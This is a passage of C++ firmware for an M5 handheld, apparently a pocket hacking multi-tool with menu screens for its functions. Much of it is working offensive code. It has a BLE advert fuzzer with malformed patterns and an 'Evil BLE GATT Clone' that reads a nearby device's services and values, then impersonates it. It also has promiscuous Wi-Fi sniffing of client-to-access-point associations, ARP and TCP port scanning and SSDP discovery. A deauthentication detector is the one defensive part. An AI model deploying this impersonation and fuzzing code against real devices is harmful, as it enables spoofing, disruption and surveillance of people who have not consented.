  M5.Lcd.drawString(String(BLE_FUZZ_N) + " fuzz patterns rotating", 8, 48);
  M5.Lcd.drawString("Oversized, nulls, ctrl, fmt...", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("FUZZ ADVERTS SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(bleFuzzSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startBleFuzz() {
  bleFuzzSent = 0; lastBleFuzz = 0;
  appState = ST_BLE_FUZZ;
  BLE.begin("");
  lastTick = millis();
  drawBleFuzzScreen();
}

void stopBleFuzz() {
  BLE.getAdvertising().stop();
  BLE.end();
}

// ======================= Network Scanner (ARP) =======================
#include "lwip/etharp.h"
#include "lwip/netif.h"
#include "lwip/ip4_addr.h"

struct OuiEntry { uint8_t b0, b1, b2; const char *name; };
static const OuiEntry OUI_TABLE[] = {
  {0xAC,0xDE,0x48,"Apple"},{0x3C,0x22,0xFB,"Apple"},{0xF0,0x18,0x98,"Apple"},
  {0x00,0x17,0xF2,"Apple"},{0xA4,0x83,0xE7,"Apple"},{0x28,0x6C,0x07,"Apple"},
  {0xEC,0x1F,0x72,"Samsung"},{0x00,0x1A,0x8A,"Samsung"},{0x8C,0x77,0x12,"Samsung"},
  {0x34,0x14,0xB5,"Samsung"},{0xB4,0x3A,0x28,"Samsung"},
  {0x3C,0x5A,0xB4,"Google"},{0xF4,0xF5,0xDB,"Google"},{0x54,0x60,0x09,"Google"},
  {0xDC,0xA6,0x32,"Raspberry"},{0xB8,0x27,0xEB,"Raspberry"},
  {0x00,0x50,0x56,"VMware"},{0x00,0x0C,0x29,"VMware"},
  {0x50,0x6B,0x4B,"Dell"},{0x34,0x17,0xEB,"Dell"},
  {0x00,0x25,0xB5,"Cisco"},{0x00,0x1B,0xD4,"Cisco"},
  {0x2C,0x6E,0x85,"Intel"},{0x68,0x05,0xCA,"Intel"},{0x00,0x1E,0x64,"Intel"},
  {0xFC,0xAA,0x14,"Giga-Byte"},{0x1C,0x1B,0x0D,"Giga-Byte"},
  {0x60,0x45,0xCB,"ASUSTek"},{0x04,0x92,0x26,"ASUSTek"},
  {0x2C,0xF0,0x5D,"Micro-Star"},{0x00,0x0D,0x56,"TP-LINK"},
  {0x24,0x0A,0xC4,"Espressif"},{0x30,0xAE,0xA4,"Espressif"},{0xA4,0xCF,0x12,"Espressif"},
  {0xCC,0x50,0xE3,"Xiaomi"},{0x64,0xCE,0x91,"Xiaomi"},{0x04,0xCF,0x8C,"Xiaomi"},
  {0x48,0x46,0xFB,"Huawei"},{0x00,0xE0,0xFC,"Huawei"},
};
#define OUI_N (sizeof(OUI_TABLE)/sizeof(OUI_TABLE[0]))

const char* ouiLookup(const uint8_t *mac) {
  for (int i = 0; i < (int)OUI_N; i++)
    if (mac[0]==OUI_TABLE[i].b0 && mac[1]==OUI_TABLE[i].b1 && mac[2]==OUI_TABLE[i].b2)
      return OUI_TABLE[i].name;
  if (mac[0] & 0x02) return "Random";
  return "?";
}

void netScanRun() {
  netDevCount = 0;
  netScanBusy = true;
  struct netif *nif = netif_default;
  if (!nif) { netScanBusy = false; return; }
  uint32_t base = ip4_addr_get_u32(netif_ip4_addr(nif));
  uint32_t mask = ip4_addr_get_u32(netif_ip4_netmask(nif));
  uint32_t net  = base & mask;
  uint32_t host = ~mask;
  uint32_t maxH = (host > 254) ? 254 : host;
  for (uint32_t i = 1; i <= maxH; i++) {
    ip4_addr_t target;
    ip4_addr_set_u32(&target, net | lwip_htonl(i));
    etharp_request(nif, &target);
    delay(3);
  }
  delay(800);
  for (size_t i = 0; i < ARP_TABLE_SIZE && netDevCount < NSCAN_MAX; i++) {
    ip4_addr_t *ip = NULL;
    struct netif *entry_nif = NULL;
    struct eth_addr *eth = NULL;
    if (etharp_get_entry(i, &ip, &entry_nif, &eth) == 0) {
      netDevs[netDevCount].ip = ip4_addr_get_u32(ip);
      memcpy(netDevs[netDevCount].mac, eth->addr, 6);
      netDevCount++;
    }
  }
  netScanBusy = false;
}

void drawNetScanScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("NET SCAN", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  if (netScanBusy) {
    M5.Lcd.setTextColor(C_ACCENT2, C_BG);
    M5.Lcd.drawString("Scanning...", 8, 34);
  } else if (netDevCount == 0) {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("No devices found", 8, 34);
    M5.Lcd.drawString("Need STA uplink (webhook settings)", 8, 48);
  } else {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString(String(netDevCount) + " devices", 8, 30);
    int vis = min(netDevCount - netScanTop, 5);
    for (int i = 0; i < vis; i++) {
      NetDev &d = netDevs[netScanTop + i];
      int y = 42 + i * 18;
      char ipStr[16];
      uint8_t *b = (uint8_t *)&d.ip;
      snprintf(ipStr, sizeof(ipStr), "%d.%d.%d.%d", b[0], b[1], b[2], b[3]);
      M5.Lcd.setTextColor(C_BONE, C_BG);
      M5.Lcd.drawString(ipStr, 8, y);
      M5.Lcd.setTextColor(C_MUTED, C_BG);
      M5.Lcd.drawString(ouiLookup(d.mac), 130, y);
      char macStr[8];
      snprintf(macStr, sizeof(macStr), "%02X:%02X", d.mac[4], d.mac[5]);
      M5.Lcd.drawString(macStr, 200, y);
    }
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString(netDevCount > 0 ? "A:ports B:scroll holdB:back" : "B:scroll  holdB:back", 6, 134);
  M5.Lcd.setTextDatum(TL_DATUM);
  drawBloodFrame();
}

void startNetScan() {
  netScanTop = 0;
  appState = ST_NET_SCAN;
  drawNetScanScreen();
  netScanRun();
  drawNetScanScreen();
}

// ======================= Evil BLE GATT Clone =======================

void cloneDump(int idx) {
  M5.Lcd.fillScreen(C_BG);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.drawString("Connecting...", 120, 40);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString(bleDevices[idx].name.length() ? bleDevices[idx].name : bleDevices[idx].addrStr, 120, 60);

  BLEScan sc = BLE.getScan();
  sc.stop();

  BLEClient cli = BLE.createClient();
  BTAddress addr(bleDevices[idx].addrStr);
  BTStatus st = cli.connect(addr, 8000);
  if (st != BTStatus::OK) {
    M5.Lcd.fillScreen(C_BG);
    M5.Lcd.setTextColor(C_DANGER, C_BG);
    M5.Lcd.drawString("Connect failed", 120, 60);
    delay(1500);
    return;
  }
  M5.Lcd.drawString("Discovering services...", 120, 75);
  cli.discoverServices();
  auto svcs = cli.getServices();

  cloneProfile.name = bleDevices[idx].name;
  cloneProfile.addr = bleDevices[idx].addrStr;
  cloneProfile.svcCount = 0;

  for (auto &svc : svcs) {
    if (cloneProfile.svcCount >= CLONE_MAX_SVCS) break;
    String su = svc.getUUID().toString();
    if (su == "1800" || su == "1801") continue;
    CloneSvc &cs = cloneProfile.svcs[cloneProfile.svcCount++];
    cs.uuid = su;
    cs.n = 0;
    auto chars = svc.getCharacteristics();
    for (auto &ch : chars) {
      if (cs.n >= CLONE_MAX_CHARS) break;
      CloneChar &cc = cs.chars[cs.n++];
      cc.uuid = ch.getUUID().toString();
      cc.props = 0;
      if (ch.canRead())         cc.props |= 0x02;
      if (ch.canWriteNoResponse()) cc.props |= 0x04;
      if (ch.canWrite())        cc.props |= 0x08;
      if (ch.canNotify())       cc.props |= 0x10;
      if (ch.canIndicate())     cc.props |= 0x20;
      if (ch.canRead()) {
        cc.value = ch.readValue();
      }
    }
  }
  cli.disconnect();
  cloneProfile.valid = true;

  M5.Lcd.fillScreen(C_BG);
  M5.Lcd.setTextColor(C_OK, C_BG);
  M5.Lcd.drawString("Cloned!", 120, 50);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString(String(cloneProfile.svcCount) + " services", 120, 70);
  delay(1200);
}

static BLEServer cloneSrv;

void cloneStartAdv() {
  if (!cloneProfile.valid) return;
  BLE.end();
  delay(100);
  String advName = cloneProfile.name.length() ? cloneProfile.name : "Clone";
  BLE.begin(advName);
  cloneSrv = BLE.createServer();

  for (int s = 0; s < cloneProfile.svcCount; s++) {
    CloneSvc &cs = cloneProfile.svcs[s];
    BLEService svc = cloneSrv.createService(BLEUUID(cs.uuid.c_str()));
    for (int c = 0; c < cs.n; c++) {
      CloneChar &cc = cs.chars[c];
      BLEProperty np = static_cast<BLEProperty>(cc.props);
      BLEPermission pm = BLEPermission::None;
      if (cc.props & 0x02) pm = pm | BLEPermission::ReadOpen;
      if (cc.props & (0x04|0x08)) pm = pm | BLEPermission::WriteOpen;
      BLECharacteristic chr = svc.createCharacteristic(BLEUUID(cc.uuid.c_str()), np, pm);
      if (cc.value.length()) chr.setValue(cc.value);
    }
  }
  cloneSrv.start();
  BLE.getAdvertising().start();
  cloneAdvertising = true;
  cloneLogCount = 0;
}

void drawClonePickScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("BLE CLONE", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  if (bleCount == 0) {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("Scanning for targets...", 8, 34);
  } else {
    int vis = min(bleCount - cloneTop, 5);
    for (int i = 0; i < vis; i++) {
      BleDevice &d = bleDevices[cloneTop + i];
      int y = 30 + i * 18;
      bool sel = (cloneTop + i == cloneSel);
      if (sel) M5.Lcd.fillRoundRect(4, y - 2, 232, 16, 4, C_ACCENT);
      String lbl = d.name.length() ? d.name : d.addrStr;
      if (lbl.length() > 20) lbl = lbl.substring(0, 19) + "~";
      M5.Lcd.setTextColor(sel ? TFT_WHITE : C_BONE, sel ? C_ACCENT : C_BG);
      M5.Lcd.drawString(lbl, 8, y);
      M5.Lcd.setTextColor(sel ? C_BONE : C_MUTED, sel ? C_ACCENT : C_BG);
      M5.Lcd.drawString(String(d.rssi), 210, y);
    }
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("B:next A:clone holdB:back", 6, 134);
  M5.Lcd.setTextDatum(TL_DATUM);
  drawBloodFrame();
}

void drawCloneRunScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("CLONE ACTIVE", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  String dn = cloneProfile.name.length() ? cloneProfile.name : cloneProfile.addr;
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.drawString("Device: " + dn, 8, 34);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Services: " + String(cloneProfile.svcCount), 8, 48);
  M5.Lcd.drawString("Addr: " + cloneProfile.addr, 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 30, 8, C_CARD);
  M5.Lcd.setTextColor(C_OK, C_CARD);
  M5.Lcd.drawString("Advertising as clone", 16, 84);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("Waiting for connections...", 16, 96);

  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:stop", 6, 134);
  M5.Lcd.setTextDatum(TL_DATUM);
  drawBloodFrame();
}

void startBleClonePick() {
  bleResetList();
  cloneSel = 0; cloneTop = 0;
  appState = ST_BLE_CLONE_PICK;
  BLE.begin("");
  BLEScan scan = BLE.getScan();
  scan.setActiveScan(true);
  scan.setInterval(100);
  scan.setWindow(99);
  scan.onResult(bleOnResult);
  scan.start(0);
  drawClonePickScreen();
  lastTick = millis();
}

void stopBleClone() {
  if (cloneAdvertising) {
    BLE.getAdvertising().stop();
    BLE.end();
    cloneAdvertising = false;
  }
}

// ======================= Packet Monitor =======================
// Real-time packet rate visualization: promiscuous mode on all channels, counting
// every frame. A rolling bar graph shows packets/sample over the last PKTMON_HIST
// intervals (each ~250 ms). Channel-hops to get a cross-spectrum view.

void pktMonCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  (void)buf; (void)type;
  pktCounter++;
}

void drawPktMonScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("PKT MONITOR", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  uint16_t maxV = 1;
  for (int i = 0; i < PKTMON_HIST; i++) if (pktHist[i] > maxV) maxV = pktHist[i];

  int gx = 8, gy = 34, gw = 224, gh = 68;
  M5.Lcd.fillRect(gx, gy, gw, gh, C_CARD);
  int bw = gw / PKTMON_HIST;
  for (int i = 0; i < PKTMON_HIST; i++) {
    int idx = (pktHistIdx + i) % PKTMON_HIST;
    int bh = (int)((uint32_t)pktHist[idx] * (gh - 2) / maxV);
    if (bh < 1 && pktHist[idx] > 0) bh = 1;
    uint16_t col = (pktHist[idx] > maxV * 3 / 4) ? C_DANGER : (pktHist[idx] > maxV / 2) ? C_ACCENT2 : C_OK;
    M5.Lcd.fillRect(gx + i * bw, gy + gh - 1 - bh, bw - 1, bh, col);
  }

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("ch" + String((int)reconChannel) + "  total:" + String(pktTotal), 8, 106);
  uint16_t last = pktHist[(pktHistIdx + PKTMON_HIST - 1) % PKTMON_HIST];
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.drawString(String(last * 4) + " pkt/s", 160, 106);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startPktMon() {
  memset(pktHist, 0, sizeof(pktHist));
  pktHistIdx = 0; pktCounter = 0; pktTotal = 0;
  WiFi.mode(WIFI_STA); WiFi.disconnect(false); delay(50);
  esp_wifi_set_promiscuous(true);
  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&pktMonCb);
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  appState = ST_PKT_MON;
  pktLastSample = millis(); lastHop = millis(); lastTick = millis();
  drawPktMonScreen();
}

void stopPktMon() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

// ======================= Deauth Detector =======================
// Blue-team mode: promiscuous sniff for deauth (0xC0) and disassoc (0xA0) frames.
// Shows a rolling graph of deauth rate + an RSSI bar for direction finding.

void deauthDetCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  uint8_t subtype = p->payload[0];
  if (subtype == 0xC0 || subtype == 0xA0) {
    deauthCounter++;
    deauthLastRssi = p->rx_ctrl.rssi;
  }
}

void drawDeauthDetScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("DEAUTH DETECT", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  uint16_t maxV = 1;
  for (int i = 0; i < DEAUTH_HIST; i++) if (deauthHist[i] > maxV) maxV = deauthHist[i];

  int gx = 8, gy = 32, gw = 224, gh = 40;
  M5.Lcd.fillRect(gx, gy, gw, gh, C_CARD);
  int bw = gw / DEAUTH_HIST;
  for (int i = 0; i < DEAUTH_HIST; i++) {
    int idx = (deauthHistIdx + i) % DEAUTH_HIST;
    int bh = (int)((uint32_t)deauthHist[idx] * (gh - 2) / maxV);
    if (bh < 1 && deauthHist[idx] > 0) bh = 1;
    M5.Lcd.fillRect(gx + i * bw, gy + gh - 1 - bh, bw - 1, bh, C_DANGER);
  }

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("ch" + String((int)reconChannel) + "  total:" + String(deauthTotal), 8, 76);

  // RSSI bar for direction finding
  int rssiNorm = constrain((int)deauthLastRssi + 100, 0, 100);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("RSSI " + String((int)deauthLastRssi) + " dBm", 8, 88);
  M5.Lcd.fillRect(8, 100, 224, 8, C_CARD);
  uint16_t barCol = rssiNorm > 60 ? C_DANGER : rssiNorm > 30 ? C_ACCENT2 : C_OK;
  M5.Lcd.fillRect(8, 100, rssiNorm * 224 / 100, 8, barCol);

  if (deauthAlert) {
    M5.Lcd.setTextColor(C_DANGER, C_BG);
    M5.Lcd.setTextSize(2);
    M5.Lcd.setTextDatum(MC_DATUM);
    M5.Lcd.drawString("! DEAUTH !", 120, 118);
    M5.Lcd.setTextDatum(TL_DATUM);
    M5.Lcd.setTextSize(1);
  } else {
    M5.Lcd.setTextColor(C_OK, C_BG);
    M5.Lcd.drawString("Monitoring...", 8, 114);
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startDeauthDet() {
  memset(deauthHist, 0, sizeof(deauthHist));
  deauthHistIdx = 0; deauthCounter = 0; deauthTotal = 0;
  deauthAlert = false; deauthLastRssi = -100;
  WiFi.mode(WIFI_STA); WiFi.disconnect(false); delay(50);
  esp_wifi_set_promiscuous(true);
  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&deauthDetCb);
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  appState = ST_DEAUTH_DET;
  deauthLastSample = millis(); lastHop = millis(); lastTick = millis();
  drawDeauthDetScreen();
}

void stopDeauthDet() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

// ======================= Station Sniffer =======================
// Track which client STAs are associated with which APs by parsing the ToDS/FromDS
// bits and address fields in data frames.

void staCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *fr = p->payload;
  if (p->rx_ctrl.sig_len < 24) return;
  uint8_t ds = fr[1] & 0x03;              // ToDS | FromDS
  const uint8_t *sta = NULL, *ap = NULL;
  if (ds == 0x01)      { sta = fr + 10; ap = fr + 4;  }  // ToDS:   addr1=BSSID, addr2=STA
  else if (ds == 0x02) { sta = fr + 4;  ap = fr + 10; }  // FromDS: addr1=STA,    addr2=BSSID
  else return;
  if (sta[0] == 0xFF) return;
  int next = (staHead + 1) % STA_Q;
  if (next == staTail) return;
  memcpy(staQ[staHead].sta, sta, 6);
  memcpy(staQ[staHead].ap,  ap,  6);
  staQ[staHead].rssi = p->rx_ctrl.rssi;
  staHead = next;
}

bool staDrain() {
  bool changed = false;
  while (staTail != staHead) {
    StaQPkt &q = staQ[staTail];
    staTail = (staTail + 1) % STA_Q;
    int found = -1;
    for (int i = 0; i < staCount; i++)
      if (memcmp(staList[i].sta, q.sta, 6) == 0) { found = i; break; }
    if (found >= 0) {
      memcpy(staList[found].ap, q.ap, 6);
      staList[found].rssi = q.rssi;
      staList[found].seen = millis();
    } else if (staCount < STA_MAX) {
      memcpy(staList[staCount].sta, q.sta, 6);
      memcpy(staList[staCount].ap,  q.ap,  6);
      staList[staCount].rssi = q.rssi;
      staList[staCount].seen = millis();
      staCount++;
      changed = true;
    }
  }
  return changed;
}

static void fmtMAC3(char *buf, const uint8_t *m) {
  snprintf(buf, 10, "%02X:%02X:%02X", m[3], m[4], m[5]);
}

String apNameForBssid(const uint8_t *bssid) {
  for (int i = 0; i < scanCount; i++)
    if (memcmp(scanBssid[i], bssid, 6) == 0) return scanSsid[i];
  return "";
}

void drawStaScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("STATIONS", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  if (staCount == 0) {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("Listening for data frames...", 8, 36);
  } else {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString(String(staCount) + " clients  ch" + String((int)reconChannel), 8, 30);
    int vis = min(staCount - staTop, 6);
    for (int i = 0; i < vis; i++) {
      StaEntry &e = staList[staTop + i];
      int y = 42 + i * 15;
      char sm[10], am[10];
      fmtMAC3(sm, e.sta);
      fmtMAC3(am, e.ap);
      String apN = apNameForBssid(e.ap);
      M5.Lcd.setTextColor(C_BONE, C_BG);
      M5.Lcd.drawString(sm, 8, y);
      M5.Lcd.setTextColor(C_MUTED, C_BG);
      M5.Lcd.drawString("->", 65, y);
      M5.Lcd.setTextColor(C_ACCENT2, C_BG);
      if (apN.length()) {
        if (apN.length() > 14) apN = apN.substring(0, 13) + "~";
        M5.Lcd.drawString(apN, 82, y);
      } else {
        M5.Lcd.drawString(am, 82, y);
      }
      M5.Lcd.setTextColor(C_MUTED, C_BG);
      M5.Lcd.drawString(String(e.rssi), 210, y);
    }
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("B:scroll  holdB:back", 6, 134);
  drawBloodFrame();
}

void startStaSniff() {
  staCount = 0; staTop = 0; staHead = staTail = 0;
  // Quick AP scan first to resolve BSSID -> SSID names
  WiFi.mode(WIFI_STA); WiFi.disconnect(false); delay(50);
  scanCount = 0;
  int n = WiFi.scanNetworks(false, true, false, 120);
  for (int i = 0; i < n && scanCount < MAX_SCAN; i++) {
    scanSsid[scanCount] = WiFi.SSID(i);
    memcpy(scanBssid[scanCount], WiFi.BSSID(i), 6);
    scanCount++;
  }
  WiFi.scanDelete();
  esp_wifi_set_promiscuous(true);
  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&staCb);
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  appState = ST_STATION_SNIFF;
  lastHop = millis(); lastTick = millis();
  drawStaScreen();
}

void stopStaSniff() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

// ======================= Port Scanner =======================
// TCP connect scan on a host discovered by the ARP network scanner.
// Scans common ports with a short timeout.

static const uint16_t COMMON_PORTS[] = {
  21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445,
  993, 995, 1433, 1883, 3306, 3389, 5900, 8080, 8443, 8888
};
#define COMMON_PORT_N (sizeof(COMMON_PORTS)/sizeof(COMMON_PORTS[0]))

const char* portService(uint16_t p) {
  switch (p) {
    case 21:   return "FTP";      case 22:   return "SSH";
    case 23:   return "Telnet";   case 25:   return "SMTP";
    case 53:   return "DNS";      case 80:   return "HTTP";
    case 110:  return "POP3";     case 135:  return "RPC";
    case 139:  return "NetBIOS";  case 143:  return "IMAP";
    case 443:  return "HTTPS";    case 445:  return "SMB";
    case 993:  return "IMAPS";    case 995:  return "POP3S";
    case 1433: return "MSSQL";    case 1883: return "MQTT";
    case 3306: return "MySQL";    case 3389: return "RDP";
    case 5900: return "VNC";      case 8080: return "HTTP-Alt";
    case 8443: return "HTTPS-Alt"; case 8888: return "HTTP-Alt2";
    default: return "";
  }
}

void pscanRun(int devIdx) {
  pscanCount = 0; pscanBusy = true; pscanTop = 0;
  uint8_t *b = (uint8_t *)&netDevs[devIdx].ip;
  IPAddress target(b[0], b[1], b[2], b[3]);
  for (int i = 0; i < (int)COMMON_PORT_N && pscanCount < PSCAN_MAX; i++) {
    WiFiClient cli;
    cli.setTimeout(400);
    bool ok = cli.connect(target, COMMON_PORTS[i]);
    if (ok) cli.stop();
    pscanResults[pscanCount].port = COMMON_PORTS[i];
    pscanResults[pscanCount].open = ok;
    pscanCount++;
  }
  pscanBusy = false;
}

void drawPortScanScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("PORT SCAN", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  if (pscanBusy) {
    M5.Lcd.setTextColor(C_ACCENT2, C_BG);
    M5.Lcd.drawString("Scanning ports...", 8, 34);
    return;
  }
  uint8_t *b = (uint8_t *)&netDevs[pscanTarget].ip;
  char ipStr[16]; snprintf(ipStr, sizeof(ipStr), "%d.%d.%d.%d", b[0], b[1], b[2], b[3]);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.drawString(String(ipStr) + "  " + String(ouiLookup(netDevs[pscanTarget].mac)), 8, 30);

  int openCount = 0;
  for (int i = 0; i < pscanCount; i++) if (pscanResults[i].open) openCount++;
  if (openCount == 0) {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("No open ports found", 8, 46);
  } else {
    int vis = 0, shown = 0;
    for (int i = 0; i < pscanCount && shown < 7; i++) {
      if (!pscanResults[i].open) continue;
      if (vis < pscanTop) { vis++; continue; }
      vis++;
      int y = 42 + shown * 13;
      M5.Lcd.setTextColor(C_OK, C_BG);
      M5.Lcd.drawString(String(pscanResults[i].port), 8, y);
      M5.Lcd.setTextColor(C_MUTED, C_BG);
      M5.Lcd.drawString(portService(pscanResults[i].port), 60, y);
      M5.Lcd.setTextColor(C_ACCENT2, C_BG);
      M5.Lcd.drawString("OPEN", 190, y);
      shown++;
    }
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("B:scroll  holdB:back", 6, 134);
  drawBloodFrame();
}

void startPortScan(int devIdx) {
  pscanTarget = devIdx;
  appState = ST_PORT_SCAN;
  drawPortScanScreen();
  pscanRun(devIdx);
  drawPortScanScreen();
}

// ======================= SSDP Discovery =======================
// UPnP/SSDP M-SEARCH to discover smart TVs, routers, IoT devices on the network.

#include <WiFiUdp.h>

void ssdpRun() {
  ssdpCount = 0; ssdpBusy = true;
  WiFiUDP udp;
  udp.beginMulticast(IPAddress(239, 255, 255, 250), 1900);
  const char *msearch =
    "M-SEARCH * HTTP/1.1\r\n"
    "HOST: 239.255.255.250:1900\r\n"
    "MAN: \"ssdp:discover\"\r\n"
    "MX: 3\r\n"
    "ST: ssdp:all\r\n\r\n";
  udp.beginPacket(IPAddress(239, 255, 255, 250), 1900);
  udp.print(msearch);
  udp.endPacket();

  unsigned long start = millis();
  while (millis() - start < 3500 && ssdpCount < SSDP_MAX) {
    int pktSz = udp.parsePacket();
    if (pktSz <= 0) { delay(10); continue; }
    char buf[512]; int rd = udp.read(buf, sizeof(buf) - 1); buf[rd] = 0;
    String resp = String(buf);
    String loc, srv, usn;
    int li = resp.indexOf("LOCATION:");
    if (li < 0) li = resp.indexOf("Location:");
    if (li >= 0) { int le = resp.indexOf("\r\n", li); loc = resp.substring(li + 9, le); loc.trim(); }
    int si = resp.indexOf("SERVER:");
    if (si < 0) si = resp.indexOf("Server:");
